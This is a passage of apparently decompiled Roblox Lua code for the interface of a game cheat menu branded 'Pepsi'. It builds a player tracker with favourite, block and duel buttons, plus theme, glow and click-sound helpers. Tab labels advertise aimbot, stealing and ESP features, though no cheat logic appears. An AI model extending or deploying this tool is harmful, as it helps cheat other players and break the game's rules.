		TextBox.BackgroundColor3 = Color3.fromRGB(42, 38, 32)
		TextBox.PlaceholderText = " username..."
		TextBox.Text = ""
		TextBox.TextColor3 = Color3.fromRGB(255, 250, 240)
		TextBox.PlaceholderColor3 = Color3.fromRGB(130, 120, 100)
		TextBox.Font = Enum.Font.Gotham
		TextBox.TextSize = 12
		TextBox.ClearTextOnFocus = false
		TextBox.Parent = Frame4
		createUICorner(TextBox, 6)

		local TextButton2 = Instance.new("TextButton")

		TextButton2.Size = UDim2.new(0, 52, 1, 0)
		TextButton2.Position = UDim2.new(1, -52, 0, 0)
		TextButton2.BackgroundColor3 = Color3.fromRGB(0, 150, 210)
		TextButton2.Text = "ADD"
		TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextButton2.Font = Enum.Font.GothamBold
		TextButton2.TextSize = 11
		TextButton2.Parent = Frame4
		createUICorner(TextButton2, 6)

		local ScrollingFrame = Instance.new("ScrollingFrame")

		ScrollingFrame.Size = UDim2.new(1, -10, 1, -86)
		ScrollingFrame.Position = UDim2.new(0, 5, 0, 84)
		ScrollingFrame.BackgroundTransparency = 1
		ScrollingFrame.BorderSizePixel = 0
		ScrollingFrame.ScrollBarThickness = 5
		ScrollingFrame.ScrollBarImageColor3 = Color3.fromRGB(0, 210, 255)
		ScrollingFrame.ScrollingDirection = Enum.ScrollingDirection.Y
		ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, 0)
		ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
		ScrollingFrame.ClipsDescendants = true
		ScrollingFrame.Parent = Frame

		local UIListLayout = Instance.new("UIListLayout")

		UIListLayout.Padding = UDim.new(0, 3)
		UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
		UIListLayout.Parent = ScrollingFrame

		local UIPadding = Instance.new("UIPadding")

		UIPadding.PaddingBottom = UDim.new(0, 6)
		UIPadding.Parent = ScrollingFrame

		local s7 = "live"
		local u1476 = false

		local function v1477()
			Live.BackgroundColor3 = s7 == "live" and Color3.fromRGB(0, 115, 165) or Color3.fromRGB(22, 30, 42)
			Fav.BackgroundColor3 = s7 == "fav" and Color3.fromRGB(0, 115, 165) or Color3.fromRGB(22, 30, 42)
			Block.BackgroundColor3 = s7 == "block" and Color3.fromRGB(0, 115, 165) or Color3.fromRGB(22, 30, 42)
		end
		local function v1478()
			for _, child in ipairs(ScrollingFrame:GetChildren()) do
				if child:IsA("Frame") or child:IsA("TextLabel") and child.Name == "Empty" then
					child:Destroy()
				end
			end
		end
		local function createFrame()
			local Frame5 = Instance.new("Frame")

			Frame5.Size = UDim2.new(1, 0, 0, 38)
			Frame5.BackgroundColor3 = Color3.fromRGB(22, 21, 18)
			Frame5.BorderSizePixel = 0
			createUICorner(Frame5, 7)

			return Frame5
		end
		local function refreshTrackPanel()
			if _trackToken ~= t1._trackToken then
				return
			end

			if u1476 then
				return
			end

			u1476 = true
			v1477()
			v1478()

			if s7 == "block" then
				local t64 = {}
				local pairs_ = pairs
				local blockedPlayers = t1.blockedPlayers or {}

				for k, blockedPlayer in pairs_(blockedPlayers) do
					if blockedPlayer then
						table.insert(t64, k)
					end
				end

				table.sort(t64)

				if #t64 == 0 then
					local TextLabel3 = Instance.new("TextLabel")

					TextLabel3.Name = "Empty"
					TextLabel3.Size = UDim2.new(1, 0, 0, 36)
					TextLabel3.BackgroundTransparency = 1
					TextLabel3.Text = "No blocked players"
					TextLabel3.TextColor3 = Color3.fromRGB(140, 130, 110)
					TextLabel3.Font = Enum.Font.Gotham
					TextLabel3.TextSize = 12
					TextLabel3.Parent = ScrollingFrame
				end

				for i, v in ipairs(t64) do
					local v1492 = createFrame()

					v1492.LayoutOrder = i
					v1492.Parent = ScrollingFrame

					local TextLabel3 = Instance.new("TextLabel")

					TextLabel3.Size = UDim2.new(1, -70, 1, 0)
					TextLabel3.Position = UDim2.new(0, 8, 0, 0)
					TextLabel3.BackgroundTransparency = 1
					TextLabel3.Text = "🚫 " .. v
					TextLabel3.TextColor3 = Color3.fromRGB(255, 200, 190)
					TextLabel3.Font = Enum.Font.GothamBold
					TextLabel3.TextSize = 12
					TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
					TextLabel3.Parent = v1492

					local TextButton3 = Instance.new("TextButton")

					TextButton3.Size = UDim2.new(0, 60, 0, 24)
					TextButton3.Position = UDim2.new(1, -66, 0.5, -12)
					TextButton3.BackgroundColor3 = Color3.fromRGB(40, 100, 60)
					TextButton3.Text = "Unblock"
					TextButton3.TextColor3 = Color3.fromRGB(255, 255, 255)
					TextButton3.Font = Enum.Font.GothamBold
					TextButton3.TextSize = 11
					TextButton3.Parent = v1492
					createUICorner(TextButton3, 5)
					TextButton3.MouseButton1Click:Connect(function()
						t1.unblockPlayer(v)
						refreshTrackPanel()
					end)
				end

				TextLabel2.Text = "—"
				u1476 = false

				return
			end

			local t65 = {}
			local favoritedPlayers = t1.favoritedPlayers or {}

			for _, favoritedPlayer in pairs(favoritedPlayers) do
				table.insert(t65, favoritedPlayer)
			end

			table.sort(t65, function(p234, p235)
				return (p234.name or "") < (p235.name or "")
			end)

			if #t65 == 0 then
				local TextLabel3 = Instance.new("TextLabel")

				TextLabel3.Name = "Empty"
				TextLabel3.Size = UDim2.new(1, 0, 0, 50)
				TextLabel3.BackgroundTransparency = 1
				TextLabel3.Text = "No favorites yet\n★ Fav on a post or ADD above"
				TextLabel3.TextColor3 = Color3.fromRGB(140, 130, 110)
				TextLabel3.Font = Enum.Font.Gotham
				TextLabel3.TextSize = 12
				TextLabel3.TextWrapped = true
				TextLabel3.Parent = ScrollingFrame
				TextLabel2.Text = "0"
				u1476 = false

				return
			end

			for i, v in ipairs(t65) do
				local v1502 = createFrame()

				v1502.LayoutOrder = i
				v1502.Parent = ScrollingFrame

				local TextLabel3 = Instance.new("TextLabel")

				TextLabel3.Size = UDim2.new(1, -66, 0, 18)
				TextLabel3.Position = UDim2.new(0, 8, 0, 3)
				TextLabel3.BackgroundTransparency = 1
				TextLabel3.Text = v.name or "?"
				TextLabel3.TextColor3 = Color3.fromRGB(255, 255, 255)
				TextLabel3.Font = Enum.Font.GothamBold
				TextLabel3.TextSize = 12
				TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
				TextLabel3.Parent = v1502

				local TextLabel4 = Instance.new("TextLabel")

				TextLabel4.Size = UDim2.new(1, -66, 0, 16)
				TextLabel4.Position = UDim2.new(0, 8, 0, 22)
				TextLabel4.BackgroundTransparency = 1
				TextLabel4.Text = s7 == "live" and "..." or "Favorited"
				TextLabel4.TextColor3 = Color3.fromRGB(160, 150, 130)
				TextLabel4.Font = Enum.Font.Gotham
				TextLabel4.TextSize = 10
				TextLabel4.TextXAlignment = Enum.TextXAlignment.Left
				TextLabel4.Parent = v1502

				if s7 == "fav" then
					local TextButton3 = Instance.new("TextButton")

					TextButton3.Size = UDim2.new(0, 56, 0, 24)
					TextButton3.Position = UDim2.new(1, -62, 0.5, -12)
					TextButton3.BackgroundColor3 = Color3.fromRGB(90, 50, 40)
					TextButton3.Text = "Remove"
					TextButton3.TextColor3 = Color3.fromRGB(255, 220, 200)
					TextButton3.Font = Enum.Font.GothamBold
					TextButton3.TextSize = 11
					TextButton3.Parent = v1502
					createUICorner(TextButton3, 5)
					TextButton3.MouseButton1Click:Connect(function()
						t1.unfavoritePlayer(v.name)
						refreshTrackPanel()
					end)
				else
					local userId = v.userId and t1._presenceCache[v.userId]

					if userId then
						TextLabel4.Text = userId.statusText or "..."
						TextLabel4.TextColor3 = userId.inBrainrot and Color3.fromRGB(100, 220, 120) or Color3.fromRGB(160, 150, 130)
					else
						TextLabel4.Text = "Tap Check"
					end

					local TextButton3 = Instance.new("TextButton")

					TextButton3.Size = UDim2.new(0, 40, 0, 22)
					TextButton3.Position = UDim2.new(1, -102, 0.5, -11)
					TextButton3.BackgroundColor3 = Color3.fromRGB(0, 105, 155)
					TextButton3.Text = "Duel"
					TextButton3.TextColor3 = Color3.fromRGB(255, 255, 255)
					TextButton3.Font = Enum.Font.GothamBold
					TextButton3.TextSize = 10
					TextButton3.Parent = v1502
					createUICorner(TextButton3, 5)
					TextButton3.MouseButton1Click:Connect(function()
						pcall(function()
							showInvitePopup(v.name, v.userId, false)
						end)
					end)

					local TextButton4 = Instance.new("TextButton")

					TextButton4.Size = UDim2.new(0, 48, 0, 22)
					TextButton4.Position = UDim2.new(1, -58, 0.5, -11)
					TextButton4.BackgroundColor3 = Color3.fromRGB(70, 60, 40)
					TextButton4.Text = "Check"
					TextButton4.TextColor3 = Color3.fromRGB(255, 230, 180)
					TextButton4.Font = Enum.Font.GothamBold
					TextButton4.TextSize = 10
					TextButton4.Parent = v1502
					createUICorner(TextButton4, 5)

					local function v1509(p236)
						if TextButton4:GetAttribute("Busy") then
							return
						end

						TextButton4:SetAttribute("Busy", true)
						TextButton4.Text = "..."
						task.spawn(function()
							local userId2 = v.userId

							if not userId2 then
								local v1511, v1512 = t1.resolveUsernameToId(v.name)

								if v1511 then
									userId2 = v1511
									v.userId = v1511

									if v1512 then
										v.name = v1512
									end

									t1.favoritedPlayers[string.lower(v.name)] = v
									task.defer(function()
										t1.saveFavoritedPlayers()
									end)
								end
							end

							if not userId2 then
								TextLabel4.Text = "Not found"
								TextButton4.Text = "Check"
								TextButton4:SetAttribute("Busy", false)

								return
							end

							local v1513, v1514 = t1.getPlayerPresence(userId2, p236)

							if TextLabel4 and TextLabel4.Parent then
								TextLabel4.Text = v1513
								TextLabel4.TextColor3 = v1514 and Color3.fromRGB(100, 220, 120) or Color3.fromRGB(160, 150, 130)
							end

							if TextButton4 and TextButton4.Parent then
								TextButton4.Text = "Check"
								TextButton4:SetAttribute("Busy", false)
							end

							local n19 = 0
							local favoritedPlayers2 = t1.favoritedPlayers or {}

							for _, v2 in pairs(favoritedPlayers2) do
								local userId3 = v2.userId
								local v1520 = userId3 and t1._presenceCache[userId3]

								if v1520 and v1520.inBrainrot then
									n19 += 1
								end
							end

							if TextLabel2 and TextLabel2.Parent then
								TextLabel2.Text = tostring(n19)
							end
						end)
					end

					TextButton4.MouseButton1Click:Connect(function()
						v1509(true)
					end)

					if not v.userId then
						task.delay(0.05 * i, function()
							if _trackToken ~= t1._trackToken then
								return
							end

							task.spawn(function()
								local v1521, v1522 = t1.resolveUsernameToId(v.name)

								if v1521 then
									v.userId = v1521

									if v1522 then
										v.name = v1522
									end

									t1.favoritedPlayers[string.lower(v.name)] = v
								end
							end)
						end)
					end
				end
			end

			task.delay(1, function()
				if _trackToken ~= t1._trackToken then
					return
				end

				local n20 = 0

				for _, v in ipairs(t65) do
					local userId = v.userId

					if userId then
						local v1527 = t1._presenceCache[userId]

						if v1527 and v1527.inBrainrot then
							n20 += 1
						end
					end
				end

				TextLabel2.Text = tostring(n20)
			end)
			u1476 = false
		end

		t1._refreshTrackPanel = refreshTrackPanel
		Live.MouseButton1Click:Connect(function()
			s7 = "live"
			refreshTrackPanel()
		end)
		Fav.MouseButton1Click:Connect(function()
			s7 = "fav"
			refreshTrackPanel()
		end)
		Block.MouseButton1Click:Connect(function()
			s7 = "block"
			refreshTrackPanel()
		end)
		TextButton2.MouseButton1Click:Connect(function()
			local v1528 = string.gsub(TextBox.Text or "", "^%s*(.-)%s*$", "%1")

			if v1528 == "" then
				return
			end

			if TextButton2:GetAttribute("Busy") then
				return
			end

			TextButton2:SetAttribute("Busy", true)
			TextButton2.Text = "..."
			t1.favoritePlayer(v1528, nil)
			TextBox.Text = ""
			s7 = "live"
			refreshTrackPanel()
			task.spawn(function()
				local v1529, v1530 = t1.resolveUsernameToId(v1528)

				if v1529 then
					local v1531 = string.lower(v1530 or v1528)
					local v1532 = t1.favoritedPlayers[v1531] or t1.favoritedPlayers[string.lower(v1528)]

					if v1532 then
						v1532.userId = v1529
						v1532.name = v1530 or v1528
						t1.favoritedPlayers[v1531] = v1532

						if string.lower(v1528) ~= v1531 then
							t1.favoritedPlayers[string.lower(v1528)] = nil
						end

						t1.saveFavoritedPlayers()
					end
				end

				if TextButton2 and TextButton2.Parent then
					TextButton2.Text = "ADD"
					TextButton2:SetAttribute("Busy", false)
				end
			end)
		end)
		refreshTrackPanel()
		task.spawn(function()
			while _trackToken == t1._trackToken and ScreenGui.Parent do
				task.wait(45)

				if _trackToken == t1._trackToken and ScreenGui.Parent and s7 == "live" then
					refreshTrackPanel()
				end
			end
		end)
	end
	t1.openPlayerLookupGui = t1.openTrackPanel
	t1.openPlayersManager = t1.openTrackPanel
	t1.openLiveOnlineChecker = t1.openTrackPanel

	local t66 = {
		Accent = Color3.fromRGB(0, 210, 255),
		Blue = Color3.fromRGB(0, 225, 255),
		Bg = Color3.fromRGB(7, 7, 8),
		Panel = Color3.fromRGB(13, 13, 14),
		Element = Color3.fromRGB(22, 30, 42),
		Hover = Color3.fromRGB(28, 52, 72),
		Stroke = Color3.fromRGB(0, 170, 220),
		Text = Color3.fromRGB(245, 250, 255),
		Muted = Color3.fromRGB(155, 175, 192),
		Title = Font.new("rbxasset://fonts/families/Montserrat.json", Enum.FontWeight.Heavy),
		Bold = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold),
		Medium = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Medium)
	}

	local function v1534(p237, p238, p239, p240)
		local instance = Instance.new(p237)

		if instance:IsA("GuiObject") then
			instance.BorderSizePixel = 0
		end

		if instance:IsA("TextLabel") or instance:IsA("TextButton") or instance:IsA("TextBox") then
			instance.FontFace = t66.Medium
			instance.TextSize = 12
			instance.TextColor3 = t66.Text
		end

		local v1536 = p239 or {}

		for k, v in pairs(v1536) do
			instance[k] = v
		end

		if p240 then
			createUICorner(instance, p240)
		end

		instance.Parent = p238

		return instance
	end
	local function v1539(p241, p242, p243)
		return v1534("UIStroke", p241, {
			Color = p242 or t66.Stroke,
			Thickness = p243 or 1,
			ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		})
	end
	local function v1540(p244)
		return v1534("UIGradient", p244, {
			Rotation = 45,
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, t66.Accent),
				ColorSequenceKeypoint.new(0.5, Color3.new(1, 1, 1)),
				ColorSequenceKeypoint.new(1, t66.Blue)
			})
		})
	end
	local function v1541(p245)
		p245.AutoButtonColor = false
		p245.MouseEnter:Connect(function()
			TweenService:Create(p245, TweenInfo.new(0.15), {
				BackgroundColor3 = t66.Hover
			}):Play()
		end)
		p245.MouseLeave:Connect(function()
			TweenService:Create(p245, TweenInfo.new(0.15), {
				BackgroundColor3 = t66.Element
			}):Play()
		end)
	end
	local function v1542(p246)
		p246.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

		local SoundService = game:GetService("SoundService")
		local color3 = Color3.fromRGB(0, 170, 255)
		local color32 = Color3.fromRGB(5, 8, 14)
		local color33 = Color3.fromRGB(18, 25, 36)
		local color34 = Color3.fromRGB(10, 15, 24)
		local color35 = Color3.fromRGB(20, 48, 68)
		local color36 = Color3.fromRGB(245, 250, 255)
		local color37 = Color3.fromRGB(165, 183, 198)
		local v1551 = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
		local ViewportSize = workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize or Vector2.new(1280, 720)
		local v1553 = v1551 and math.min(ViewportSize.X, ViewportSize.Y) >= 700
		local v1554 = v1551 and (v1553 and 0.9 or 0.8) or 1
		local u1555 = false
		local t67 = {}

		local function v1557()
			return u1555 or t1._unloading == true
		end
		local function v1558(p247)
			local connection = RunService.RenderStepped:Connect(p247)

			table.insert(t67, connection)

			return connection
		end
		local function v1560(p248)
			local connection = UserInputService.InputChanged:Connect(p248)

			table.insert(t67, connection)

			return connection
		end

		local Frame
		local UIScale
		local tabs = {}
		local t68 = {
			refreshers = {},
			pages = {},
			tabOrder = {},
			tabIndex = {},
			seq = setmetatable({}, {
				__mode = "k"
			}),
			seqN = 0,
			adopted = setmetatable({}, {
				__mode = "k"
			}),
			sealed = false,
			TAB_COUNT = 4
		}
		local v1566 = t68
		local GuiService = game:GetService("GuiService")
		local Debris = game:GetService("Debris")

		v1566.Theme = {
			Accent = color3,
			Blue = Color3.fromRGB(0, 225, 255),
			Bg = color32,
			Panel = color34,
			Element = color33,
			Hover = color35,
			Stroke = Color3.fromRGB(0, 170, 220),
			Text = color36,
			SubText = color37,
			Muted = Color3.fromRGB(105, 145, 170)
		}
		v1566.Fonts = {
			Title = Font.new("rbxasset://fonts/families/Montserrat.json", Enum.FontWeight.Heavy),
			Bold = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold),
			Medium = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Medium),
			Regular = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Regular)
		}
		v1566.LOGO = t1.zlLogoAsset or ""

		local ViewportSize2 = workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize or Vector2.new(1280, 720)

		v1566.compact = v1551 and not v1553
		v1566.rail = true

		if v1566.compact then
			v1566.WINDOW = Vector2.new(340, math.clamp(math.floor(ViewportSize2.Y / math.max(v1554, 0.1)) - 30, 300, 440))
		else
			v1566.WINDOW = Vector2.new(372, 520)
		end

		v1566.SIDEBAR = 0
		v1566.COLS = 1
		v1566.COL_W = v1566.WINDOW.X - v1566.SIDEBAR - 32
		v1566.ROW_W = v1566.COL_W - 12
		v1566.TAB_INFO = {
			Speed = "Speed presets, carry and auto path",
			Combat = "Movement, aimbot, steal and counters",
			Visual = "Sky, ESP, cosmetics and crosshair",
			Keys = "Bind any action to any key or button",
			Config = "Share your setup with a PEPSI- key",
			Settings = "Theme, interface and tool windows"
		}
		v1566.DEFAULT_SECTION = {
			Settings = "Tools"
		}
		v1566.new = function(p249, p250, p251)
			local instance = Instance.new(p249)
			local v1571
			local v1572 = p250 or {}

			for k, v in pairs(v1572) do
				if k == "Parent" then
					v1571 = v
				else
					instance[k] = v
				end
			end

			local v1575 = p251 or {}

			for _, v in ipairs(v1575) do
				v.Parent = instance
			end

			if v1571 then
				instance.Parent = v1571
			end

			return instance
		end
		v1566.text = function(p252, p253)
			if p252.BackgroundTransparency == nil then
				p252.BackgroundTransparency = 1
			end

			p252.TextColor3 = p252.TextColor3 or v1566.Theme.Text
			p252.FontFace = p252.FontFace or v1566.Fonts.Medium
			p252.TextSize = p252.TextSize or 13
			p252.TextXAlignment = p252.TextXAlignment or Enum.TextXAlignment.Left

			local Class = p252.Class or "TextLabel"

			p252.Class = nil

			return v1566.new(Class, p252, p253)
		end
		v1566.corner = function(p254)
			local new = v1566.new
			local s8 = "UICorner"
			local t69 = {
				CornerRadius = UDim.new(0, p254 or 8)
			}

			return new(s8, t69)
		end
		v1566.stroke = function(p255, p256, p257)
			return v1566.new("UIStroke", {
				Color = p255,
				Thickness = p256 or 1,
				Transparency = p257 or 0,
				ApplyStrokeMode = Enum.ApplyStrokeMode.Border
			})
		end
		v1566.padding = function(p258, p259, p260, p261)
			local new = v1566.new
			local s9 = "UIPadding"
			local t70 = {
				PaddingTop = UDim.new(0, p258)
			}
			local n21 = 0

			t70.PaddingBottom = UDim.new(n21, p259 or p258)
			t70.PaddingLeft = UDim.new(n21, p260 or p258)
			t70.PaddingRight = UDim.new(n21, p261 or p260 or p258)

			return new(s9, t70)
		end
		v1566.list = function(p262, p263)
			return v1566.new("UIListLayout", {
				Padding = UDim.new(0, p262 or 0),
				SortOrder = Enum.SortOrder.LayoutOrder,
				FillDirection = p263 and Enum.FillDirection.Horizontal or Enum.FillDirection.Vertical
			})
		end
		v1566.tween = function(p264, p265, p266, p267, p268)
			local tween = TweenService:Create(p264, TweenInfo.new(p265, p267 or Enum.EasingStyle.Quint, p268 or Enum.EasingDirection.Out), p266)

			tween:Play()

			return tween
		end
		v1566.lighter = function(p269, p270)
			return p269:Lerp(Color3.new(1, 1, 1), p270 or 0.3)
		end
		v1566.darker = function(p271, p272)
			return p271:Lerp(Color3.new(0, 0, 0), p272 or 0.4)
		end
		v1566.glow = function(p273)
			local Layers = p273.Layers or 8
			local Spread = p273.Spread or 3
			local v1589 = Layers * Spread
			local CanvasGroup = v1566.new("CanvasGroup", {
				Name = p273.Name or "PepsiGlow",
				BackgroundTransparency = 1,
				Size = p273.Size + UDim2.fromOffset(v1589 * 2, v1589 * 2),
				Position = p273.Position or UDim2.fromScale(0.5, 0.5),
				AnchorPoint = p273.AnchorPoint or Vector2.new(0.5, 0.5),
				ZIndex = p273.ZIndex or 0,
				Parent = p273.Parent
			})
			local t71 = {}
			local v1592 = 1 - (p273.Intensity or 0.4) / Layers

			for i = Layers, 1, -1 do
				local v1594 = i * Spread
				local v1595 = #t71 + 1
				local new = v1566.new
				local s10 = "Frame"
				local t72 = {
					Size = UDim2.new(1, -v1589 * 2 + v1594 * 2, 1, -v1589 * 2 + v1594 * 2),
					Position = UDim2.fromScale(0.5, 0.5),
					AnchorPoint = Vector2.new(0.5, 0.5),
					BackgroundColor3 = p273.Color or Color3.new(0, 0, 0),
					BackgroundTransparency = v1592,
					BorderSizePixel = 0,
					Parent = CanvasGroup
				}
				local t73 = {}
				local corner = v1566.corner
				local Radius = p273.Radius or 0

				do
					local values = table.pack(corner(Radius + v1594))

					table.move(values, 1, values.n, 1, t73)
				end

				t71[v1595] = new(s10, t72, t73)
			end

			local function v1603(p274)
				for _, v in ipairs(t71) do
					v.BackgroundColor3 = p274
				end
			end

			return CanvasGroup, v1603
		end
		v1566.onAccent = function(p275)
			table.insert(v1566.refreshers, p275)
			pcall(p275)
		end
		v1566.refreshAccent = function()
			v1566.Theme.Accent = t1._PepsiccAccent or color3

			for _, refresher in ipairs(v1566.refreshers) do
				pcall(refresher)
			end
		end
		v1566.mouse = function()
			local mouseLocation = UserInputService:GetMouseLocation()

			if p246.IgnoreGuiInset then
				return mouseLocation
			end

			local ok, result = pcall(function()
				return GuiService:GetGuiInset()
			end)
			local v1611 = ok and mouseLocation - result or mouseLocation

			return v1611
		end
		v1566.scale = function()
			local n22 = 1
			local UIScale2 = Frame and Frame:FindFirstChildOfClass("UIScale")

			if UIScale2 then
				n22 *= UIScale2.Scale
			end

			if UIScale then
				n22 *= UIScale.Scale
			end

			return math.max(n22, 0.01)
		end
		v1566.CLICK_SOUNDS = {
			Soft = "rbxasset://sounds/clickfast.wav",
			Switch = "rbxasset://sounds/switch.wav",
			Button = "rbxasset://sounds/button.wav",
			Off = ""
		}
		v1566.CLICK_ORDER = {
			"Soft",
			"Switch",
			"Button",
			"Off"
		}

		if not v1566.CLICK_SOUNDS[tostring(t1._PepsiccClickSound)] then
			t1._PepsiccClickSound = "Soft"
		end

		local Sound = v1566.new("Sound", {
			Name = "PepsiClick",
			SoundId = v1566.CLICK_SOUNDS.Soft,
			Volume = 0.4,
			Parent = p246
		})

		v1566.playClick = function(p276)
			local v1615 = tostring(t1._PepsiccClickSound or "Soft")

			if v1615 == "Off" or t1._PepsiccUISounds == false then
				return
			end

			local Soft = v1566.CLICK_SOUNDS[v1615] or v1566.CLICK_SOUNDS.Soft

			if Sound.SoundId ~= Soft then
				Sound.SoundId = Soft
			end

			Sound.PlaybackSpeed = 1 + ((p276 or 1) - 1) * 0.5
			pcall(function()
				SoundService:PlayLocalSound(Sound)
			end)
		end
		v1566.fizz = function(p277, p278)
			if not p277 or not p277.Parent then
				return
			end

			local v1617 = p277.AbsolutePosition + p277.AbsoluteSize / 2
			local n23 = 1
			local v1619 = p278 or 6

			for i = n23, v1619 do
				local v1621 = math.random(3, 6)
				local Frame2 = v1566.new("Frame", {
					Name = "PepsiFizz",
					Size = UDim2.fromOffset(v1621, v1621),
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.fromOffset(v1617.X + math.random(-8, 8), v1617.Y + math.random(-4, 4)),
					BackgroundColor3 = math.random() < 0.6 and v1566.Theme.Accent or Color3.new(1, 1, 1),
					BackgroundTransparency = 0.2,
					BorderSizePixel = 0,
					ZIndex = 60,
					Parent = p246
				}, { v1566.corner(v1621) })
				local v1623 = 0.5 + math.random() * 0.4

				v1566.tween(Frame2, v1623, {
					Position = UDim2.fromOffset(v1617.X + math.random(-14, 14), v1617.Y - math.random(18, 40)),
					BackgroundTransparency = 1,
					Size = UDim2.fromOffset(v1621 * 0.4, v1621 * 0.4)
				}, Enum.EasingStyle.Quad)
				Debris:AddItem(Frame2, v1623 + 0.05)
			end
		end
		v1566.ripple = function(p279, p280)
			v1566.playClick(1 + math.random() * 0.12)

			if not p279 or not p279.Parent then
				return
			end

			if p279:IsA("GuiButton") then
				p279.ClipsDescendants = true
			end

			local v1624 = v1566.scale()
			local v1625 = (v1566.mouse() - p279.AbsolutePosition) / v1624
			local v1626 = math.max(p279.AbsoluteSize.X, p279.AbsoluteSize.Y) / v1624 * 2.2
			local new = v1566.new
			local s11 = "Frame"
			local v1629 = new(s11, {
				Name = "PepsiRipple",
				Size = UDim2.fromOffset(0, 0),
				Position = UDim2.fromOffset(v1625.X, v1625.Y),
				AnchorPoint = Vector2.new(0.5, 0.5),
				BackgroundColor3 = p280 or Color3.new(1, 1, 1),
				BackgroundTransparency = 0.75,
				BorderSizePixel = 0,
				ZIndex = 3,
				Parent = p279
			}, { v1566.corner(1000) })

			v1566.tween(v1629, 0.55, {
				Size = UDim2.fromOffset(v1626, v1626),
				BackgroundTransparency = 1
			})
			Debris:AddItem(v1629, 0.6)
		end
		v1566.chevron = function(p281, p282, p283)
			local Frame2 = v1566.new("Frame", {
				Name = "Chevron",
				Size = UDim2.fromOffset(12, 12),
				Position = UDim2.fromScale(0.5, 0.5),
				AnchorPoint = Vector2.new(0.5, 0.5),
				BackgroundTransparency = 1,
				ZIndex = p283 or 20,
				Parent = p281
			})

			for _, v in ipairs({
				-1,
				1
			}) do
				local new = v1566.new
				local s12 = "Frame"
				local t74 = {
					Size = UDim2.fromOffset(7, 2),
					Position = UDim2.new(0.5, v * 2.2, 0.5, 0),
					AnchorPoint = Vector2.new(0.5, 0.5),
					Rotation = -v * 45,
					BackgroundColor3 = p282 or v1566.Theme.SubText,
					BorderSizePixel = 0
				}
				local v1636 = p283

				t74.ZIndex = v1636 or 20
				t74.Parent = Frame2
				new(s12, t74, { v1566.corner(1) })
			end

			return Frame2
		end
		v1566.drawIcon = function(p284, p285)
			if not p284 or not p284:IsA("GuiObject") then
				return
			end

			pcall(function()
				p284.Text = ""
			end)

			local PepsiIcon = p284:FindFirstChild("PepsiIcon")

			if PepsiIcon then
				PepsiIcon:Destroy()
			end

			local zIndex = p284.ZIndex + 1
			local Frame2 = Instance.new("Frame")

			Frame2.Name = "PepsiIcon"
			Frame2.BackgroundTransparency = 1
			Frame2.AnchorPoint = Vector2.new(0.5, 0.5)
			Frame2.Position = UDim2.fromScale(0.5, 0.5)
			Frame2.SizeConstraint = Enum.SizeConstraint.RelativeYY
			Frame2.Size = UDim2.fromScale(0.86, 0.86)
			Frame2.ZIndex = zIndex
			Frame2.Parent = p284

			local t75 = {}
			local t76 = {}

			local function createFrame(p286, p287, p288, p289)
				local Frame3 = Instance.new("Frame")

				Frame3.BackgroundTransparency = 1
				Frame3.AnchorPoint = Vector2.new(0.5, 0.5)
				Frame3.Position = UDim2.fromScale(p286, p287)
				Frame3.Size = UDim2.fromScale(p288, p288)
				Frame3.Rotation = p289 or 0
				Frame3.ZIndex = zIndex
				Frame3.Parent = Frame2

				return Frame3
			end
			local function v1644(p290, p291, p292, p293, p294, p295, p296, p297)
				local Frame3 = Instance.new("Frame")

				Frame3.BorderSizePixel = 0
				Frame3.AnchorPoint = Vector2.new(0.5, 0.5)
				Frame3.Position = UDim2.fromScale(p291, p292)
				Frame3.Size = UDim2.fromScale(p293, p294)
				Frame3.Rotation = p295 or 0
				Frame3.ZIndex = p297 or zIndex

				local UICorner = Instance.new("UICorner")

				UICorner.CornerRadius = p296 and UDim.new(1, 0) or UDim.new(0.5, 0)
				UICorner.Parent = Frame3
				Frame3.Parent = p290
				t75[#t75 + 1] = Frame3

				return Frame3, UICorner
			end
			local function createFrame2(p298, p299, p300, p301, p302, p303, p304)
				local Frame3 = Instance.new("Frame")

				Frame3.BackgroundTransparency = 1
				Frame3.AnchorPoint = Vector2.new(0.5, 0.5)
				Frame3.Position = UDim2.fromScale(p299, p300)
				Frame3.Size = UDim2.fromScale(p301, p302)
				Frame3.ZIndex = p304 or zIndex

				local UICorner = Instance.new("UICorner")

				UICorner.CornerRadius = p303 or UDim.new(1, 0)
				UICorner.Parent = Frame3

				local UIStroke = Instance.new("UIStroke")

				UIStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
				UIStroke.Parent = Frame3
				Frame3.Parent = p298
				t76[#t76 + 1] = UIStroke

				return Frame3
			end
			local function v1651(p305, p306, p307, p308)
				local v1652 = p307 / 2.8284271247461903

				v1644(p305, p306 - v1652 / 2, 0.5 - v1652, p307, p308, 45)
				v1644(p305, p306 - v1652 / 2, 0.5 + v1652, p307, p308, -45)
			end
			local function v1653(p309, p310, p311, p312, p313)
				v1651(createFrame(p309, p310, p311, p312), 0.5, 0.78, p313 / p311)
			end

			if p285 == "speed" or p285 == "carry" then
				v1653(0.36, 0.5, 0.56, 0, 0.13)
				v1653(0.66, 0.5, 0.56, 0, 0.13)
			elseif p285 == "right" then
				v1653(0.55, 0.5, 0.78, 0, 0.1495)
			elseif p285 == "left" then
				v1653(0.45, 0.5, 0.78, 180, 0.1495)
			elseif p285 == "up" then
				v1653(0.5, 0.56, 0.7, -90, 0.13)
			elseif p285 == "down" then
				v1653(0.5, 0.44, 0.7, 90, 0.13)
			elseif p285 == "combat" or p285 == "close" then
				v1644(Frame2, 0.5, 0.5, 0.82, 0.13, 45)
